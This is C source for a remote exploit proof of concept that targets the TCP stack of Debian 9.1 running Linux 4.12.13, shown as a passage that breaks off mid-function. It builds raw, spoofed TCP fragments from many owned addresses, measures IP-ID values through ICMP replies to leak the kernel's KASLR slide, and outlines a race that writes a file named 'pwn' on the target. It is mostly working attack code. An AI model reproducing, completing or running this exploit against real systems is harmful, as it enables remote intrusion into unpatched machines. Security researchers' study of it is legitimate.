/*
 * THE TCP RCE: IP-ID KASLR leak and TCP request-option race
 *
 * Target: Debian 9.1 (Stretch), Linux 4.12.13-1~bpo9+1
 *
 * Usage: ./poc IFACE OWNED_24_NETWORK TARGET_IP
 *
 * Copyright (c) 2026 Hyunwoo Kim (@v4bel)
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <linux/rtnetlink.h>
#include <net/if.h>
#include <net/if_arp.h>
#include <netinet/if_ether.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

static pthread_mutex_t ui_lock = PTHREAD_MUTEX_INITIALIZER;
static bool ui_tty;
static bool trace_enabled;
static bool ui_active_line;
static unsigned int ui_stage = 1;
static uint64_t ui_last_draw_ns;
static uint64_t ui_last_done;
static int ui_last_plain_bucket = -1;
static bool ui_plain_spinner_announced;

static const char *const ui_stage_name[] = { "",
					     "Network preparation",
					     "IP-ID observation",
					     "KASLR slide calculation",
					     "Write attempts",
					     "Payload maintenance",
					     "PoC transmission" };

static uint64_t ui_now_ns(void)
{
	struct timespec ts;

	if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0)
		return 0;
	return (uint64_t)ts.tv_sec * UINT64_C(1000000000) + ts.tv_nsec;
}

static void ui_clear_locked(void)
{
	if (ui_active_line && ui_tty)
		fputs("\r\033[2K", stdout);
	ui_active_line = false;
}

static void ui_init(void)
{
	const char *plain = getenv("POC_PLAIN_LOG");
	const char *verbose = getenv("POC_VERBOSE");
	const char *term = getenv("TERM");

	setvbuf(stdout, NULL, _IONBF, 0);
	trace_enabled = verbose && strcmp(verbose, "0") != 0;
	ui_tty = isatty(STDOUT_FILENO) && !(plain && strcmp(plain, "0")) &&
		 !(term && strcmp(term, "dumb") == 0) && !trace_enabled;
}

static void ui_banner(void)
{
	fputs(" _____ _   _ _____   _____ ____ ____    ____   ____ _____\n"
	      "|_   _| | | | ____| |_   _/ ___|  _ \\  |  _ \\ / ___| ____|\n"
	      "  | | | |_| |  _|     | || |   | |_) | | |_) | |   |  _|\n"
	      "  | | |  _  | |___    | || |___|  __/  |  _ <| |___| |___\n"
	      "  |_| |_| |_|_____|   |_| \\____|_|     |_| \\_\\\\____|_____|\n"
	      "\n"
	      "                   Hyunwoo Kim (@v4bel)\n\n",
	      stdout);
}

static void ui_set_stage(unsigned int stage)
{
	pthread_mutex_lock(&ui_lock);
	ui_clear_locked();
	ui_stage = stage;
	ui_last_draw_ns = 0;
	ui_last_done = 0;
	ui_last_plain_bucket = -1;
	ui_plain_spinner_announced = false;
	pthread_mutex_unlock(&ui_lock);
}

static void ui_line(const char *fmt, ...)
{
	va_list ap;

	pthread_mutex_lock(&ui_lock);
	ui_clear_locked();
	va_start(ap, fmt);
	vfprintf(stdout, fmt, ap);
	va_end(ap);
	fputc('\n', stdout);
	pthread_mutex_unlock(&ui_lock);
}

static void ui_format_count(uint64_t value, char out[32])
{
	char reverse[32];
	unsigned int count = 0, digits = 0;

	do {
		if (digits != 0 && digits % 3 == 0)
			reverse[count++] = ',';
		reverse[count++] = (char)('0' + value % 10);
		value /= 10;
		digits++;
	} while (value != 0);
	for (unsigned int i = 0; i < count; i++)
		out[i] = reverse[count - 1 - i];
	out[count] = '\0';
}

static void ui_progress(const char *label, uint64_t done, uint64_t total,
			const char *unit)
{
	if (total == 0)
		return;
	pthread_mutex_lock(&ui_lock);
	if (done < ui_last_done)
		done = ui_last_done;
	else
		ui_last_done = done;
	if (done > total)
		done = total;
	unsigned int percent = (unsigned int)(done * 100 / total);
	char done_text[32], total_text[32];

	ui_format_count(done, done_text);
	ui_format_count(total, total_text);
	if (!ui_tty) {
		int bucket = (int)(percent / 10);

		if (bucket > ui_last_plain_bucket) {
			fprintf(stdout, "%s %3u%% | %s/%s %s\n", label, percent,
				done_text, total_text, unit);
			ui_last_plain_bucket = bucket;
		}
		pthread_mutex_unlock(&ui_lock);
		return;
	}
	uint64_t now = ui_now_ns();

	if (done < total && ui_last_draw_ns &&
	    now - ui_last_draw_ns < UINT64_C(100000000)) {
		pthread_mutex_unlock(&ui_lock);
		return;
	}
	ui_last_draw_ns = now;
	unsigned int filled = percent * 20 / 100;

	fputs("\r\033[2K", stdout);
	fprintf(stdout, "%-23s %3u%% ▕", label, percent);
	for (unsigned int i = 0; i < 20; i++)
		fputs(i < filled ? "█" : " ", stdout);
	fprintf(stdout, "▏ %s/%s %s", done_text, total_text, unit);
	fflush(stdout);
	ui_active_line = true;
	pthread_mutex_unlock(&ui_lock);
}

static void ui_spinner(const char *label, unsigned int tick)
{
	static const char *const frames[] = { "⠋", "⠙", "⠹", "⠸", "⠼",
					      "⠴", "⠦", "⠧", "⠇", "⠏" };
	if (!ui_tty) {
		pthread_mutex_lock(&ui_lock);
		if (!ui_plain_spinner_announced) {
			fprintf(stdout, "%s\n", label);
			ui_plain_spinner_announced = true;
		}
		pthread_mutex_unlock(&ui_lock);
		return;
	}
	pthread_mutex_lock(&ui_lock);
	fprintf(stdout, "\r\033[2K%s %s", frames[tick % 10], label);
	fflush(stdout);
	ui_active_line = true;
	pthread_mutex_unlock(&ui_lock);
}

static void ui_fail(int status, const char *fmt, ...) __attribute__((noreturn));
static void ui_fail(int status, const char *fmt, ...)
{
	char reason[256];
	va_list ap;

	va_start(ap, fmt);
	vsnprintf(reason, sizeof(reason), fmt, ap);
	va_end(ap);
	pthread_mutex_lock(&ui_lock);
	ui_clear_locked();
	fflush(stdout);
	fprintf(stderr, "✗ %s failed | %s\n", ui_stage_name[ui_stage], reason);
	fprintf(stderr, "✗ PoC stopped | stage %u | exit status: %d\n",
		ui_stage, status);
	fflush(stderr);
	pthread_mutex_unlock(&ui_lock);
	exit(status);
}

static void ui_fail_errno(int status, const char *operation)
	__attribute__((noreturn));
static void ui_fail_errno(int status, const char *operation)
{
	int saved = errno;

	ui_fail(status, "%s: %s", operation, strerror(saved));
}

static void trace_printf(const char *fmt, ...)
{
	if (!trace_enabled)
		return;
	va_list ap;

	va_start(ap, fmt);
	vfprintf(stderr, fmt, ap);
	va_end(ap);
}

#define CREATED_FILE_NAME "pwn"
#define CREATED_FILE_PATH_PADDED "/////////../" CREATED_FILE_NAME
#define CREATED_FILE_PATH_SUFFIX (CREATED_FILE_PATH_PADDED + 8)

#ifndef POC_WRITER_ATTEMPTS
#define POC_WRITER_ATTEMPTS 8000U
#endif

#define CREATOR_MAINTENANCE_NS UINT64_C(200000000000)
#define CREATOR_MAINTENANCE_INTERVAL_NS UINT64_C(20000000)

enum {
	TARGET_PORT = 80,
	WRITER_ATTEMPTS = POC_WRITER_ATTEMPTS,
	WRITER_FLOWS_PER_ALIAS = 800,
	OWNED_ALIAS_COUNT = 251,
	ALIASES = OWNED_ALIAS_COUNT,
	ROUNDS = 20,
	WAVES = 2,
	GROUP_SIZE = 40,
	GROUPS_PER_ROUND = (ALIASES + GROUP_SIZE - 1) / GROUP_SIZE,
	BUCKET_COUNT = ROUNDS * GROUPS_PER_ROUND,
	SAMPLE_COUNT = ROUNDS * ALIASES,
	MIN_PAIRS = 6,
	MAX_PAIRS = 96,
	SOLVER_WORKERS = 16,
	SLIDES_PER_WORKER = 32,
	CREATOR_REBURST_COUNT = 3,
	CREATOR_PACKETS_PER_BURST = 32,
	CREATOR_REBURST_INTERVAL_NS = 8000000,
	CREATOR_FLOW_DWELL_NS = 20000000,
	CREATOR_MAINTENANCE_PACKETS = 64,
};

#define FRAGMENT_LEAD_NS INT64_C(2000)
#define GROOM_DELAY_NS INT64_C(50000)

_Static_assert(sizeof(CREATED_FILE_NAME) == 4,
	       "the creator filename must contain exactly three bytes");
_Static_assert(sizeof(CREATED_FILE_PATH_PADDED) == 16,
	       "the canonical padded creator path must occupy sixteen bytes");
_Static_assert(sizeof(CREATED_FILE_PATH_PADDED) - 8 == 8,
	       "the /../pwn suffix and terminator must occupy eight bytes");
_Static_assert(WRITER_ATTEMPTS > 0 && WRITER_ATTEMPTS <= 200800,
	       "writer attempts must fit the owned-/24 source-port schedule");
_Static_assert((SOLVER_WORKERS * SLIDES_PER_WORKER) == 512,
	       "solver ranges must cover all KASLR slides exactly once");
_Static_assert((CREATOR_REBURST_COUNT - 1) * CREATOR_REBURST_INTERVAL_NS <
		       CREATOR_FLOW_DWELL_NS,
	       "all creator rebursts must fit inside the flow dwell");
_Static_assert(CREATOR_MAINTENANCE_NS >= UINT64_C(200000000000),
	       "creator-only maintenance must cover delayed callbacks");

struct poc_config {
	char interface[IFNAMSIZ];
	struct in_addr owned_network;
	struct in_addr target;
	unsigned int ifindex;
	uint8_t source_mac[ETH_ALEN];
	uint8_t next_hop_mac[ETH_ALEN];
};

struct ipid_pair {
	uint32_t address_a;
	uint32_t address_b;
};

struct solver_input {
	struct ipid_pair pairs[MAX_PAIRS];
	unsigned int count;
};

static uint64_t link_now_ms(void)
{
	struct timespec ts;

	if (clock_gettime(CLOCK_MONOTONIC, &ts))
		ui_fail_errno(2, "monotonic clock");
	return (uint64_t)ts.tv_sec * 1000 + (uint64_t)ts.tv_nsec / 1000000;
}

static uint32_t route_next_hop(uint32_t target_ip, unsigned int ifindex)
{
	struct {
		struct nlmsghdr nl;
		struct rtmsg route;
		char attribute[RTA_SPACE(sizeof(target_ip))];
	} request = { 0 };
	struct sockaddr_nl kernel = { .nl_family = AF_NETLINK };
	struct rtattr *attribute;
	char response[8192];
	int fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);

	if (fd < 0)
		ui_fail_errno(2, "route lookup socket");
	request.nl.nlmsg_len = NLMSG_LENGTH(sizeof(request.route));
	request.nl.nlmsg_type = RTM_GETROUTE;
	request.nl.nlmsg_flags = NLM_F_REQUEST;
	request.nl.nlmsg_seq = 1;
	request.route.rtm_family = AF_INET;
	request.route.rtm_dst_len = 32;
	attribute = (struct rtattr *)((char *)&request +
				      NLMSG_ALIGN(request.nl.nlmsg_len));
	attribute->rta_type = RTA_DST;
	attribute->rta_len = RTA_LENGTH(sizeof(target_ip));
	memcpy(RTA_DATA(attribute), &target_ip, sizeof(target_ip));
	request.nl.nlmsg_len = NLMSG_ALIGN(request.nl.nlmsg_len) +
			       RTA_LENGTH(sizeof(target_ip));
	if (sendto(fd, &request, request.nl.nlmsg_len, 0,
		   (struct sockaddr *)&kernel,
		   sizeof(kernel)) != (ssize_t)request.nl.nlmsg_len) {
		ui_fail_errno(2, "route lookup request");
	}
	for (;;) {
		ssize_t received = recv(fd, response, sizeof(response), 0);
		int remaining;

		if (received < 0 && errno == EINTR)
			continue;
		if (received <= 0)
			ui_fail_errno(2, "route lookup response");
		remaining = (int)received;
		for (struct nlmsghdr *nl = (struct nlmsghdr *)response;
		     NLMSG_OK(nl, remaining); nl = NLMSG_NEXT(nl, remaining)) {
			uint32_t gateway = target_ip;
			unsigned int outgoing = 0;

			if (nl->nlmsg_seq != 1)
				continue;
			if (nl->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *error = NLMSG_DATA(nl);

				errno = nl->nlmsg_len >= NLMSG_LENGTH(sizeof(
								 *error)) ?
						-error->error :
						EPROTO;
				ui_fail_errno(2, "route lookup");
			}
			if (nl->nlmsg_type != RTM_NEWROUTE)
				continue;
			struct rtmsg *route = NLMSG_DATA(nl);

			if (route->rtm_family != AF_INET ||
			    route->rtm_type != RTN_UNICAST) {
				ui_fail(2, "target has no unicast IPv4 route");
			}
			int attributes = RTM_PAYLOAD(nl);

			for (struct rtattr *a = RTM_RTA(route);
			     RTA_OK(a, attributes);
			     a = RTA_NEXT(a, attributes)) {
				if (a->rta_type == RTA_OIF &&
				    RTA_PAYLOAD(a) == sizeof(outgoing))
					memcpy(&outgoing, RTA_DATA(a),
					       sizeof(outgoing));
				if (a->rta_type == RTA_GATEWAY &&
				    RTA_PAYLOAD(a) == sizeof(gateway))
					memcpy(&gateway, RTA_DATA(a),
					       sizeof(gateway));
			}
			close(fd);
			if (outgoing != ifindex) {
				ui_fail(2,
					"target route uses a different source interface");
			}
			return gateway;
		}
	}
}

static void resolve_source_link(const char *ifname, uint32_t target_ip,
				uint8_t own_mac[6], uint8_t next_mac[6])
{
	struct ifreq ifr = { 0 };
	struct sockaddr_ll bind_addr = { .sll_family = AF_PACKET,
					 .sll_protocol = htons(ETH_P_ARP) };
	struct sockaddr_ll broadcast = { .sll_family = AF_PACKET,
					 .sll_protocol = htons(ETH_P_ARP),
					 .sll_halen = ETH_ALEN };
	struct {
		struct ethhdr eth;
		struct ether_arp arp;
	} request = { 0 };
	uint32_t own_ip, next_ip;
	unsigned int ifindex;
	int control, fd;
	char next_text[INET_ADDRSTRLEN];

	if (strlen(ifname) >= IFNAMSIZ)
		ui_fail(2, "invalid source interface");
	ifindex = if_nametoindex(ifname);
	if (!ifindex)
		ui_fail(2, "invalid source interface");
	control = socket(AF_INET, SOCK_DGRAM, 0);
	if (control < 0)
		ui_fail_errno(2, "interface lookup socket");
	strcpy(ifr.ifr_name, ifname);
	if (ioctl(control, SIOCGIFHWADDR, &ifr))
		ui_fail_errno(2, "source MAC lookup");
	if (ifr.ifr_hwaddr.sa_family != ARPHRD_ETHER)
		ui_fail(2, "source interface does not use Ethernet");
	memcpy(own_mac, ifr.ifr_hwaddr.sa_data, 6);
	if (ioctl(control, SIOCGIFADDR, &ifr))
		ui_fail_errno(2, "source IPv4 lookup");
	own_ip = ((struct sockaddr_in *)&ifr.ifr_addr)->sin_addr.s_addr;
	close(control);
	next_ip = route_next_hop(target_ip, ifindex);

	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
	if (fd < 0)
		ui_fail_errno(2, "ARP socket");
	bind_addr.sll_ifindex = (int)ifindex;
	broadcast.sll_ifindex = (int)ifindex;
	memset(broadcast.sll_addr, 0xff, ETH_ALEN);
	if (bind(fd, (struct sockaddr *)&bind_addr, sizeof(bind_addr)))
		ui_fail_errno(2, "ARP socket bind");
	memset(request.eth.h_dest, 0xff, ETH_ALEN);
	memcpy(request.eth.h_source, own_mac, ETH_ALEN);
	request.eth.h_proto = htons(ETH_P_ARP);
	request.arp.ea_hdr.ar_hrd = htons(ARPHRD_ETHER);
	request.arp.ea_hdr.ar_pro = htons(ETH_P_IP);
	request.arp.ea_hdr.ar_hln = ETH_ALEN;
	request.arp.ea_hdr.ar_pln = 4;
	request.arp.ea_hdr.ar_op = htons(ARPOP_REQUEST);
	memcpy(request.arp.arp_sha, own_mac, ETH_ALEN);
	memcpy(request.arp.arp_spa, &own_ip, 4);
	memcpy(request.arp.arp_tpa, &next_ip, 4);
	for (int attempt = 0; attempt < 3; attempt++) {
		uint64_t until = link_now_ms() + 1000;

		if (sendto(fd, &request, sizeof(request), 0,
			   (struct sockaddr *)&broadcast,
			   sizeof(broadcast)) != (ssize_t)sizeof(request)) {
			ui_fail_errno(2, "ARP request send");
		}
		for (;;) {
			struct pollfd pfd = { .fd = fd, .events = POLLIN };
			uint8_t frame[256];
			uint64_t now = link_now_ms();

			if (now >= until)
				break;
			int timeout = (int)(until - now);
			int ready = poll(&pfd, 1, timeout);

			if (ready < 0 && errno == EINTR)
				continue;
			if (ready < 0)
				ui_fail_errno(2, "ARP response wait");
			if (!ready || !(pfd.revents & POLLIN))
				continue;
			ssize_t size = recv(fd, frame, sizeof(frame), 0);

			if (size < (ssize_t)sizeof(request))
				continue;
			const struct ethhdr *eth = (const struct ethhdr *)frame;
			const struct ether_arp *arp =
				(const struct ether_arp *)(frame +
							   sizeof(*eth));
			if (eth->h_proto != htons(ETH_P_ARP) ||
			    memcmp(eth->h_dest, own_mac, ETH_ALEN) ||
			    arp->ea_hdr.ar_hrd != htons(ARPHRD_ETHER) ||
			    arp->ea_hdr.ar_pro != htons(ETH_P_IP) ||
			    arp->ea_hdr.ar_hln != ETH_ALEN ||
			    arp->ea_hdr.ar_pln != 4 ||
			    arp->ea_hdr.ar_op != htons(ARPOP_REPLY) ||
			    memcmp(arp->arp_spa, &next_ip, 4) ||
			    memcmp(arp->arp_tpa, &own_ip, 4) ||
			    memcmp(arp->arp_sha, eth->h_source, ETH_ALEN))
				continue;
			memcpy(next_mac, arp->arp_sha, ETH_ALEN);
			close(fd);
			struct in_addr address = { .s_addr = next_ip };

			if (!inet_ntop(AF_INET, &address, next_text,
				       sizeof(next_text))) {
				ui_fail_errno(2, "next hop address format");
			}
			trace_printf(
				"[network] next hop iface=%s address=%s mac=%02x:%02x:%02x:%02x:%02x:%02x\n",
				ifname, next_text, next_mac[0], next_mac[1],
				next_mac[2], next_mac[3], next_mac[4],
				next_mac[5]);
			fflush(stdout);
			return;
		}
	}
	ui_fail(2, "next hop did not answer ARP");
}

static const uint64_t bucket_gap_ns = 3000000000ULL;
static const uint64_t sample_gap_ns = 400000ULL;
static const uint64_t wave_gap_ns = 450000000000ULL;
static uint8_t permutations[ROUNDS][ALIASES];

static uint32_t next_random(uint32_t *state)
{
	uint32_t value = *state;

	value ^= value << 13;
	value ^= value >> 17;
	value ^= value << 5;
	*state = value;
	return value;
}

static void init_permutations(void)
{
	for (int round = 0; round < ROUNDS; round++) {
		uint32_t state = UINT32_C(0x9e3779b9) ^
				 (UINT32_C(0x85ebca6b) * (uint32_t)(round + 1));
		for (int i = 0; i < ALIASES; i++)
			permutations[round][i] = (uint8_t)(i + 3);
		for (int i = ALIASES - 1; i > 0; i--) {
			int j = (int)(next_random(&state) % (uint32_t)(i + 1));
			uint8_t swap = permutations[round][i];

			permutations[round][i] = permutations[round][j];
			permutations[round][j] = swap;
		}
	}
}

static int group_of(int index)
{
	return (index / ALIASES) * GROUPS_PER_ROUND +
	       (index % ALIASES) / GROUP_SIZE;
}

static int group_start(int group)
{
	return (group / GROUPS_PER_ROUND) * ALIASES +
	       (group % GROUPS_PER_ROUND) * GROUP_SIZE;
}

static int group_end(int group)
{
	int end = group_start(group) + GROUP_SIZE;
	int round_end = (group / GROUPS_PER_ROUND + 1) * ALIASES;

	return end < round_end ? end : round_end;
}

static uint8_t alias_octet(int index)
{
	return permutations[index / ALIASES][index % ALIASES];
}

static uint64_t monotonic_ns(void)
{
	struct timespec ts;

	if (clock_gettime(CLOCK_MONOTONIC, &ts))
		ui_fail_errno(2, "monotonic clock");
	return (uint64_t)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
}

static void pause_until(uint64_t when)
{
	struct timespec ts = { .tv_sec = when / 1000000000ULL,
			       .tv_nsec = when % 1000000000ULL };
	while (clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &ts, NULL) ==
	       EINTR) {
	}
}

static uint16_t checksum(const void *data, size_t size)
{
	const uint8_t *p = data;
	uint32_t sum = 0;

	while (size >= 2) {
		sum += ((uint16_t)p[0] << 8) | p[1];
		p += 2;
		size -= 2;
	}
	if (size)
		sum += (uint16_t)p[0] << 8;
	while (sum >> 16)
		sum = (sum & 0xffffu) + (sum >> 16);
	return (uint16_t)~sum;
}

static struct in_addr owned_alias_address(const struct poc_config *config,
					  unsigned int index)
{
	struct in_addr address;
	uint32_t network = ntohl(config->owned_network.s_addr);

	address.s_addr = htonl(network | alias_octet((int)index));
	return address;
}

static void send_first_fragment(int fd, const struct poc_config *config,
				int wave, int index)
{
	uint8_t frame[ETH_HLEN + sizeof(struct iphdr) + 24] = { 0 };
	struct ethhdr *eth = (struct ethhdr *)frame;
	struct iphdr *ip = (struct iphdr *)(frame + ETH_HLEN);
	struct tcphdr *tcp = (struct tcphdr *)(frame + ETH_HLEN + sizeof(*ip));
	struct sockaddr_ll dest = { .sll_family = AF_PACKET,
				    .sll_protocol = htons(ETH_P_IP),
				    .sll_ifindex = (int)config->ifindex,
				    .sll_halen = ETH_ALEN };
	memcpy(eth->h_dest, config->next_hop_mac, ETH_ALEN);
	memcpy(eth->h_source, config->source_mac, ETH_ALEN);
	eth->h_proto = htons(ETH_P_IP);
	memcpy(dest.sll_addr, config->next_hop_mac, ETH_ALEN);
	ip->version = 4;
	ip->ihl = 5;
	ip->tot_len = htons(sizeof(*ip) + 24);
	ip->id = htons(0x4000 + wave * SAMPLE_COUNT + index);
	ip->frag_off = htons(IP_MF);
	ip->ttl = 64;
	ip->protocol = IPPROTO_TCP;
	ip->saddr = owned_alias_address(config, (unsigned int)index).s_addr;
	ip->daddr = config->target.s_addr;
	ip->check = htons(checksum(ip, sizeof(*ip)));
	tcp->source = htons(41000 + index);
	tcp->dest = htons(TARGET_PORT);
	tcp->seq = htonl(0x12340000u + index);
	tcp->doff = 5;
	tcp->syn = 1;

	if (sendto(fd, frame, sizeof(frame), 0, (struct sockaddr *)&dest,
		   sizeof(dest)) != sizeof(frame)) {
		ui_fail_errno(2, "IP-ID probe send");
	}
}

static int select_independent_pairs(const struct poc_config *config,
				    const uint8_t seen[WAVES][SAMPLE_COUNT],
				    const uint16_t ids[WAVES][SAMPLE_COUNT],
				    const uint64_t times[WAVES][SAMPLE_COUNT],
				    struct solver_input *input)
{
	uint8_t used_alias[254] = { 0 };

	memset(input, 0, sizeof(*input));
	trace_printf("[ipid] selecting independent address pairs\n");
	for (int group = 0; group < BUCKET_COUNT; group++) {
		for (int a = group_start(group); a < group_end(group); a++) {
			for (int b = a + 1; b < group_end(group); b++) {
				uint8_t aa_octet = alias_octet(a),
					bb_octet = alias_octet(b);
				if (used_alias[aa_octet] ||
				    used_alias[bb_octet])
					continue;
				int good = 1;
				uint16_t direction =
					(uint16_t)(ids[0][a] - ids[0][b]);
				if (direction != 1 && direction != UINT16_MAX)
					continue;
				for (int wave = 0; wave < WAVES; wave++) {
					uint64_t ta = times[wave][a],
						 tb = times[wave][b];
					uint64_t span = ta > tb ? ta - tb :
								  tb - ta;
					if (!seen[wave][a] || !seen[wave][b] ||
					    span > 20000000ULL ||
					    (uint16_t)(ids[wave][a] -
						       ids[wave][b]) !=
						    direction)
						good = 0;
				}
				if (!good)
					continue;
				struct in_addr aa = owned_alias_address(
					config, (unsigned int)a);
				struct in_addr bb = owned_alias_address(
					config, (unsigned int)b);
				char name_a[INET_ADDRSTRLEN],
					name_b[INET_ADDRSTRLEN];
				inet_ntop(AF_INET, &aa, name_a, sizeof(name_a));
				inet_ntop(AF_INET, &bb, name_b, sizeof(name_b));
				trace_printf(
					"[ipid] pair=%u aliases=%s,%s ids=%u,%u/%u,%u delta_ms=%.3f,%.3f\n",
					input->count + 1, name_a, name_b,
					ids[0][a], ids[0][b], ids[1][a],
					ids[1][b],
					((double)(int64_t)times[0][a] -
					 (double)(int64_t)times[0][b]) /
						1e6,
					((double)(int64_t)times[1][a] -
					 (double)(int64_t)times[1][b]) /
						1e6);
				used_alias[aa_octet] = used_alias[bb_octet] = 1;
				input->pairs[input->count++] =
					(struct ipid_pair){
						.address_a = aa.s_addr,
						.address_b = bb.s_addr,
					};
				if (input->count == MAX_PAIRS)
					goto pairs_done;
			}
		}
	}
pairs_done:
	trace_printf("[ipid] usable pairs=%u\n", input->count);
	return input->count >= MIN_PAIRS ? 0 : 3;
}

struct probe_context {
	const struct poc_config *config;
	int fd;
	uint64_t start;
	uint8_t seen[WAVES][SAMPLE_COUNT];
	uint16_t ids[WAVES][SAMPLE_COUNT];
	uint64_t times[WAVES][SAMPLE_COUNT];
	int counts[WAVES];
};

static void *probe_receiver_main(void *argument)
{
	struct probe_context *probe = argument;
	const struct poc_config *config = probe->config;
	uint64_t deadline = probe->start + UINT64_C(950000000000);

	while (monotonic_ns() < deadline) {
		struct pollfd pfd = { .fd = probe->fd, .events = POLLIN };
		int ready = poll(&pfd, 1, 100);

		if (ready < 0) {
			if (errno == EINTR)
				continue;
			ui_fail_errno(3, "IP-ID receiver poll");
		}
		if (!ready)
			continue;
		uint8_t frame[2048];
		ssize_t n = recv(probe->fd, frame, sizeof(frame), 0);

		if (n < ETH_HLEN + (ssize_t)sizeof(struct iphdr) + 8 +
				(ssize_t)sizeof(struct iphdr) + 4)
			continue;
		struct ethhdr *eth = (struct ethhdr *)frame;

		if (memcmp(eth->h_dest, config->source_mac, ETH_ALEN) ||
		    ntohs(eth->h_proto) != ETH_P_IP)
			continue;
		struct iphdr *outer = (struct iphdr *)(frame + ETH_HLEN);

		if (outer->version != 4 || outer->ihl < 5 ||
		    outer->protocol != IPPROTO_ICMP ||
		    outer->saddr != config->target.s_addr)
			continue;
		size_t olen = (size_t)outer->ihl * 4;

		if ((size_t)n < ETH_HLEN + olen + 8 + sizeof(struct iphdr) + 4)
			continue;
		uint8_t *icmp = frame + ETH_HLEN + olen;

		if (icmp[0] != ICMP_TIME_EXCEEDED ||
		    icmp[1] != ICMP_EXC_FRAGTIME)
			continue;
		struct iphdr *quoted = (struct iphdr *)(icmp + 8);

		if (quoted->version != 4 || quoted->ihl != 5 ||
		    quoted->protocol != IPPROTO_TCP ||
		    quoted->daddr != config->target.s_addr ||
		    quoted->saddr != outer->daddr)
			continue;
		int ordinal = ntohs(quoted->id) - 0x4000;

		if (ordinal < 0 || ordinal >= WAVES * SAMPLE_COUNT)
			continue;
		int wave = ordinal / SAMPLE_COUNT;
		int index = ordinal % SAMPLE_COUNT;

		if (quoted->saddr !=
			    owned_alias_address(config, (unsigned int)index)
				    .s_addr ||
		    probe->seen[wave][index])
			continue;
		probe->seen[wave][index] = 1;
		probe->ids[wave][index] = ntohs(outer->id);
		probe->times[wave][index] = monotonic_ns();
		probe->counts[wave]++;
		char alias[INET_ADDRSTRLEN];

		inet_ntop(AF_INET, &quoted->saddr, alias, sizeof(alias));
		trace_printf(
			"[ipid] reply wave=%d probe=%d address=%s id=%u ttl=%u quoted_id=%u\n",
			wave, index, alias, ntohs(outer->id), outer->ttl,
			ntohs(quoted->id));
		fflush(stdout);
		if (probe->counts[0] == SAMPLE_COUNT &&
		    probe->counts[1] == SAMPLE_COUNT)
			break;
	}
	trace_printf("[ipid] replies first=%d second=%d expected_per_wave=%d\n",
		     probe->counts[0], probe->counts[1], SAMPLE_COUNT);
	fflush(stdout);

	return NULL;
}

static int collect_ipid_pairs(const struct poc_config *config,
			      struct solver_input *input)
{
	struct probe_context probe = { .config = config, .fd = -1 };
	struct sockaddr_ll bind_address = {
		.sll_family = AF_PACKET,
		.sll_protocol = htons(ETH_P_IP),
		.sll_ifindex = (int)config->ifindex,
	};
	pthread_t receiver;
	int receive_buffer = 8 * 1024 * 1024;
	socklen_t option_length = sizeof(receive_buffer);
	int rc;

	probe.fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_IP));
	if (probe.fd < 0)
		ui_fail_errno(3, "IP-ID probe socket");
	if (setsockopt(probe.fd, SOL_SOCKET, SO_RCVBUF, &receive_buffer,
		       sizeof(receive_buffer)))
		trace_printf("[ipid] receive buffer setup: %s\n",
			     strerror(errno));
	if (!getsockopt(probe.fd, SOL_SOCKET, SO_RCVBUF, &receive_buffer,
			&option_length))
		trace_printf("[ipid] receive buffer=%d bytes\n",
			     receive_buffer);
	if (bind(probe.fd, (struct sockaddr *)&bind_address,
		 sizeof(bind_address)))
		ui_fail_errno(3, "IP-ID probe bind");
	probe.start = monotonic_ns() + UINT64_C(100000000);
	rc = pthread_create(&receiver, NULL, probe_receiver_main, &probe);
	if (rc != 0)
		ui_fail(3, "could not start IP-ID receiver: %s", strerror(rc));
	for (int wave = 0; wave < WAVES; wave++) {
		uint64_t wave_start =
			probe.start + (uint64_t)wave * wave_gap_ns;
		for (int i = 0; i < SAMPLE_COUNT; i++) {
			uint64_t send_time =
				wave_start +
				(uint64_t)group_of(i) * bucket_gap_ns +
				(uint64_t)((i % ALIASES) % GROUP_SIZE) *
					sample_gap_ns;
			pause_until(send_time);
			send_first_fragment(probe.fd, config, wave, i);
			uint64_t sent = (uint64_t)wave * SAMPLE_COUNT + i + 1;

			if (i + 1 == SAMPLE_COUNT ||
			    group_of(i + 1) != group_of(i))
				ui_progress("Collecting IP-ID", sent,
					    WAVES * SAMPLE_COUNT, "probes");
		}
		trace_printf(
			"[ipid] probes sent wave=%d count=%d groups=%d spacing_ns=%llu first_ns=%llu last_ns=%llu\n",
			wave, SAMPLE_COUNT, BUCKET_COUNT,
			(unsigned long long)bucket_gap_ns,
			(unsigned long long)wave_start,
			(unsigned long long)(wave_start +
					     (BUCKET_COUNT - 1) *
						     bucket_gap_ns +
					     (group_end(BUCKET_COUNT - 1) -
					      group_start(BUCKET_COUNT - 1) -
					      1) * sample_gap_ns));
		fflush(stdout);
	}
	unsigned int tick = 0;

	do {
		rc = pthread_tryjoin_np(receiver, NULL);
		if (rc == EBUSY) {
			ui_spinner("Waiting for remaining IP-ID replies...",
				   tick++);
			struct timespec delay = { .tv_sec = 0,
						  .tv_nsec = 100000000 };
			nanosleep(&delay, NULL);
		}
	} while (rc == EBUSY);
	if (rc != 0)
		ui_fail(3, "could not join IP-ID receiver: %s", strerror(rc));
	struct tpacket_stats stats;
	socklen_t stats_len = sizeof(stats);

	if (!getsockopt(probe.fd, SOL_PACKET, PACKET_STATISTICS, &stats,
			&stats_len))
		trace_printf("[ipid] socket packets=%u drops=%u\n",
			     stats.tp_packets, stats.tp_drops);
	fflush(stdout);
	close(probe.fd);
	return select_independent_pairs(config, probe.seen, probe.ids,
					probe.times, input);
}

static inline uint32_t rol(uint32_t x, unsigned int n)
{
	return (x << n) | (x >> (32 - n));
}

static inline uint32_t jhash3(uint32_t a, uint32_t b, uint32_t c,
			      uint32_t secret)
{
	uint32_t seed = secret + UINT32_C(0xdeadbeef) + 12;

